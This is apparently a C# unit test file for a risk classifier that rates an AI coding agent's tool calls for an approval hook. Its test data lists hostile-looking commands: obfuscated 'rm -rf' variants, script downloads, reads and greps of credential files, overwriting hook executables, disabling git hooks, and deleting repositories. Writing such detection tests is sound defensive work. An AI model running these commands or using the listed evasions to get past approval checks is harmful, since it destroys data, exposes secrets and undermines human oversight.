using System.Text.Json;
using HerdrBridge.Approval;

namespace HerdrBridge.Tests;

/// <summary>
/// Review Phase 4b (review/phase4b.md §2.2–§2.5), Härtung Runde 2: jeder dort genannte Fall ergibt jetzt „hoch“;
/// Gegenproben bleiben normal. Platzhalterpfade, nichts wird ausgeführt.
/// </summary>
public class ReviewPhase4bRiskTests
{
    private const string Cwd = @"C:\repo\sub";
    private const string Nbsp = "\u00A0";
    private const string Vt = "\u000B";
    private const string EnDash = "\u2013";

    private sealed class FakeEnv : IRiskEnvironment
    {
        public string? GetEnvironmentVariable(string name) => name.ToUpperInvariant() switch
        {
            "USERPROFILE" => @"C:\Users\t",
            "APPDATA" => @"C:\Users\t\AppData\Roaming",
            "LOCALAPPDATA" => @"C:\Users\t\AppData\Local",
            _ => null,
        };

        public string? FindGitRoot(string directory) =>
            directory.StartsWith(@"C:\repo", StringComparison.OrdinalIgnoreCase) ? @"C:\repo" : null;
    }

    private static readonly FakeEnv Env = new();

    private static RiskResult Shell(string command, string tool = "Bash") =>
        RiskClassifier.Classify(tool, JsonDocument.Parse(JsonSerializer.Serialize(new { command })).RootElement, Cwd, Env);

    private static RiskResult Tool(string tool, object input) =>
        RiskClassifier.Classify(tool, JsonDocument.Parse(JsonSerializer.Serialize(input)).RootElement, Cwd, Env);

    // ---------- §2.2 M-4 ----------

    public static TheoryData<string> M4_Cases => new()
    {
        // Löschen außerhalb: Präfix-Optionen, unbekannte Präfixe, find -delete, rimraf
        "env -u X rm -rf /c/Beispiel/ausserhalb",
        "exec -a x rm -rf /c/Beispiel/ausserhalb",
        "timeout 99 rm -rf /c/Beispiel/ausserhalb",
        "nice rm -rf /c/Beispiel/ausserhalb",
        "nice -n 5 npm test",
        "stdbuf -oL rm x",
        "setsid rm -rf /c/Beispiel/ausserhalb",
        "sudo -u root ls",
        "xargs -0 rm",
        "find /c/Beispiel/ausserhalb -delete",
        "find . -name x -exec rm {} +",
        "find . -execdir rm {} +",
        "npx rimraf C:\\Beispiel\\ausserhalb",
        "rimraf C:\\Beispiel\\ausserhalb",
        // Befehlswort aus Variable/Ausdruck/Glob/Escape
        "r${u}m -rf /c/Beispiel",
        "\"$(echo rm)\" -rf /c/Beispiel",
        "\"${x:-rm}\" -rf /c/Beispiel",
        "r\\m -rf /c/Beispiel",
        "/usr/bin/r?.exe -rf /c/Beispiel",
        "& \"Remove-Item$null\" C:\\Beispiel -Recurse",
        "& \"Remove$()-Item\" C:\\Beispiel -Recurse",
        "& \u2018Remove-Item\u2019 C:\\Beispiel -Recurse",
        // Trennzeichen NBSP/VT
        "Remove-Item" + Nbsp + "-Recurse" + Nbsp + "C:\\Beispiel",
        "git" + Nbsp + "push" + Nbsp + "--force",
        "Remove-Item" + Vt + "-Recurse" + Vt + "C:\\Beispiel",
        // Inline-Interpreter
        "python3 -c'import shutil; shutil.rmtree(\"C:/Beispiel\")'",
        "node --eval=\"require('fs').rmSync('C:/Beispiel')\"",
        "node -pe \"require('fs').rmSync('x')\"",
        "python -Ic \"print(1)\"",
        // Wrapper mit Optionen
        "cmd /c python -c __import__('shutil').rmtree('C:/Beispiel')",
        "pwsh -c python -c print(1)",
        "cmd /c curl -o a.ps1 https://example.invalid/a.ps1",
        "cmd /c git -c alias.p=push p",
        "bash -lc \"curl -o a https://example.invalid/a\"",
        // git -c über Umgebung
        "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0='push --force' git p",
        "env GIT_CONFIG_PARAMETERS=\"'alias.p=push --force'\" git p",
        // Download in Datei
        "curl -sLo a.ps1 https://example.invalid/a.ps1",
        "curl -fsSLo a.ps1 https://example.invalid/a.ps1",
        "curl -sO https://example.invalid/a.ps1",
        "iwr https://example.invalid/a.ps1 " + EnDash + "OutFile a.ps1",
        // System
        "Start-Process pwsh " + EnDash + "Verb RunAs",
    };

    [Theory]
    [MemberData(nameof(M4_Cases))]
    public void M4_AllReviewCases_AreHigh(string command) => Assert.True(Shell(command, "PowerShell").High, command);

    [Fact]
    public void M4_NonAscii_OutsideQuotes_IsUnclear_InsideQuotes_Normal()
    {
        Assert.Equal(RiskGroups.Unclear, Shell("ls" + Nbsp + "-la").Group);
        Assert.Equal(RiskGroups.Unclear, Shell("echo Größe").Group);
        Assert.False(Shell("git commit -m \"Größe ändern – fertig\"").High);
        Assert.False(Shell("echo 'Straße'").High);
    }

    [Theory]
    [InlineData("C:\\Windows\\System32\\netsh.exe wlan show")] // war System, jetzt „\“ im Befehlswort
    [InlineData("& .\\build.ps1")]                            // M-4.2: „\“ im Befehlswort
    public void M4_PathInCommandWord_IsHigh(string command) => Assert.True(Shell(command, "PowerShell").High, command);

    // ---------- §2.3 M-1b ----------

    [Theory]
    [InlineData(@"C:\Users\t\.claude\.credentials.json")]
    [InlineData(@"C:\Users\t\.claude\hooks\x.json")]
    [InlineData(@"C:\Users\t\.claude\projects\x\abc.jsonl")]
    [InlineData(@"C:\Users\t\.claude.json.backup")]
    [InlineData(@"C:\repo\.credentials")]
    public void M1b_Read_SecretLocations_AreHigh(string path) => Assert.True(Tool("Read", new { file_path = path }).High, path);

    [Fact]
    public void M1b_Read_ClaudeMemory_IsNormal() =>
        Assert.False(Tool("Read", new { file_path = @"C:\Users\t\.claude\projects\x\memory\MEMORY.md" }).High);

    [Theory]
    [InlineData("cat ~/.claude/s*.json")]
    [InlineData("cat ~/.claude/settings.js?n")]
    [InlineData("cat .en?")]
    [InlineData("cat ~/.claude.jso?")]
    [InlineData("ls ~/.ssh/*")]
    [InlineData("cat $APPDATA/Strata/*")]
    [InlineData("grep -r token C:\\Users\\t\\.claude")]
    [InlineData("grep -r token C:\\Users\\t")]
    [InlineData("grep -rn token ~")]
    [InlineData("rg token C:/Users/t")]
    [InlineData("Get-ChildItem -Recurse C:\\Users\\t")]
    [InlineData("findstr /s token C:\\Users\\t\\*")]
    public void M1b_Shell_WildcardsAndSearchRoots_AreHigh(string command) => Assert.True(Shell(command).High, command);

    [Theory]
    [InlineData("Grep", @"C:\Users\t\.claude")]
    [InlineData("Grep", @"C:\Users\t")]
    [InlineData("Grep", @"C:\")]
    [InlineData("Glob", @"C:\Users\t")]
    public void M1b_GrepGlob_RootIsAncestorOfSecret_IsHigh(string tool, string path) =>
        Assert.True(Tool(tool, new { pattern = "token", path }).High, path);

    [Fact]
    public void M1b_Glob_AbsolutePatternOverHome_IsHigh() =>
        Assert.True(Tool("Glob", new { pattern = "C:/Users/t/**/*.json" }).High);

    // ---------- §2.4 M-1h ----------

    [Theory]
    [InlineData("Copy-Item evil.exe $env:LOCALAPPDATA\\herdr-ha-bridge\\hook\\herdr-approve.exe")]
    [InlineData("Set-Content -Path $env:APPDATA\\herdr-ha-bridge\\jobs.yaml -Value x")]
    [InlineData("cp evil.yaml \"$APPDATA/herdr-ha-bridge/jobs.yaml\"")]
    [InlineData("echo x > .githooks/pre-commit")]
    [InlineData("cp x.json .mcp.json")]
    [InlineData("cp x.ps1 $PROFILE")]
    [InlineData("Copy-Item x.json $env:USERPROFILE\\.claude\\hooks\\x.json")]
    [InlineData("cmd /c mklink /J lnk C:\\Users\\t\\.claude")]
    [InlineData("mklink /J lnk C:\\Beispiel")]
    [InlineData("New-Item -ItemType Junction -Path lnk -Target C:\\Beispiel")]
    [InlineData("New-Item -ItemType SymbolicLink -Path lnk -Target C:\\Beispiel")]
    [InlineData("New-Item -ItemType HardLink -Path lnk -Target C:\\Beispiel\\x")]
    [InlineData("subst X: C:\\Beispiel")]
    [InlineData("ln -s C:/Beispiel lnk")]
    [InlineData("echo x > .git/config")]
    public void M1h_ShellWritesToSecurityFilesAndLinks_AreHigh(string command) =>
        Assert.True(Shell(command, "PowerShell").High, command);

    // ---------- §2.5 N-6 / N-7 / N-8 ----------

    [Theory]
    [InlineData("Write", @"C:\repo\build.ps1")]
    [InlineData("Write", @"C:\repo\tools\x.psm1")]
    [InlineData("Write", @"C:\repo\run.sh")]
    [InlineData("Edit", @"C:\repo\make.cmd")]
    [InlineData("Write", @"C:\repo\make.bat")]
    [InlineData("Write", @"C:\repo\build.ps1.")]
    [InlineData("Write", @"C:\repo\.git\config")]
    [InlineData("Edit", @"C:\repo\.git\hooks\pre-commit")]
    [InlineData("Write", @".git/config")]
    public void N6_WriteScriptsAndGitInternals_AreHigh(string tool, string path) =>
        Assert.True(Tool(tool, new { file_path = path }).High, path);

    [Fact]
    public void N6_ReadScript_IsNormal() => Assert.False(Tool("Read", new { file_path = @"C:\repo\build.ps1" }).High);

    [Theory]
    [InlineData("mcp__db__query")]
    [InlineData("mcp__fs__readwrite_file")]
    [InlineData("mcp__x__get_or_create_and_publish")]
    [InlineData("mcp__x__listen_and_send")]
    [InlineData("mcp__x__getOrCreateItem")]
    [InlineData("mcp__claude_ai_Claude_Docs__query")]
    public void N7_McpPrefixWithoutSeparator_IsHigh(string tool) => Assert.True(Tool(tool, new { x = "y" }).High, tool);

    [Theory]
    [InlineData("mcp__x__get_file")]
    [InlineData("mcp__x__list-items")]
    [InlineData("mcp__x__getFileMetadata")]
    [InlineData("mcp__x__search_files")]
    [InlineData("mcp__x__read_file_content")]
    [InlineData("mcp__x__query_status")]
    [InlineData("mcp__claude_ai_Claude_Docs__read")]
    [InlineData("mcp__HA__ha_get_state")]
    public void N7_McpReadingWithSeparator_Normal(string tool) => Assert.False(Tool(tool, new { x = "y" }).High, tool);

    [Theory]
    [InlineData("git config remote.origin.url https://example.invalid/x.git")]
    [InlineData("git config alias.sync push")]
    [InlineData("git config core.hooksPath /dev/null")]
    [InlineData("git config --unset core.hooksPath")]
    [InlineData("git config set core.hooksPath x")]
    [InlineData("git commit -n -m x")]
    [InlineData("git commit -anm x")]
    [InlineData("git commit --no-verify -m x")]
    [InlineData("git commit --no-ver -m x")]
    [InlineData("git merge --no-verify feature")]
    [InlineData("git send-pack --force origin main")]
    [InlineData("gh repo delete x/y --yes")]
    [InlineData("gh api -X DELETE repos/x/y")]
    [InlineData("gh api repos/x/y")]
    [InlineData("gh pr merge 1")]
    [InlineData("gh")]
    public void N8_GitConfigAndGh_AreHigh(string command) => Assert.True(Shell(command).High, command);

    [Theory]
    [InlineData("git config user.name")]
    [InlineData("git config --get user.email")]
    [InlineData("git config --list")]
    [InlineData("git config -l")]
    [InlineData("git config get user.name")]
    [InlineData("gh pr list")]
    [InlineData("gh pr view 1")]
    [InlineData("gh run list --limit 5")]
    [InlineData("gh status")]
    [InlineData("gh --version")]
    public void N8_ReadingGitConfigAndGh_Normal(string command) => Assert.False(Shell(command).High, command);

    // ---------- Gegenproben ----------

    [Theory]
    [InlineData("npm test")]
    [InlineData("dotnet build")]
    [InlineData("dotnet test HerdrBridge.slnx")]
    [InlineData("git status")]
    [InlineData("git commit -m \"Fix: Parser\"")]
    [InlineData("git log --oneline -5")]
    [InlineData("timeout 30 npm test")]
    [InlineData("nice npm test")]
    [InlineData("env FOO=1 npm test")]
    [InlineData("FOO=1 npm test")]
    [InlineData("python -m pytest")]
    [InlineData("node scripts/build.js")]
    [InlineData("grep -r TODO src")]
    [InlineData("rg TODO")]
    [InlineData("ls -la")]
    [InlineData("cat *.log")]
    [InlineData("curl -s https://example.invalid/api")]
    [InlineData("powershell -NoProfile -Command Get-Date")]
    [InlineData("cmd /c dir")]
    [InlineData("bash -c ls")]
    [InlineData("find . -name \"*.cs\"")]
    public void Counterchecks_Normal(string command) => Assert.False(Shell(command, "PowerShell").High, command);

    [Fact]
    public void Counterchecks_Tools_Normal()
    {
        Assert.False(Tool("Read", new { file_path = @"C:\repo\src\Program.cs" }).High);
        Assert.False(Tool("Edit", new { file_path = @"C:\repo\README.md" }).High);
        Assert.False(Tool("Write", new { file_path = @"C:\repo\docs\plan.md" }).High);
        Assert.False(Tool("Grep", new { pattern = "TODO", path = @"C:\repo" }).High);
        Assert.False(Tool("Grep", new { pattern = "TODO" }).High); // cwd = Repo
        Assert.False(Tool("Glob", new { pattern = "src/**/*.cs" }).High);
        Assert.False(Tool("mcp__HA__ha_get_state", new { entity_id = "light.x" }).High);
    }
}
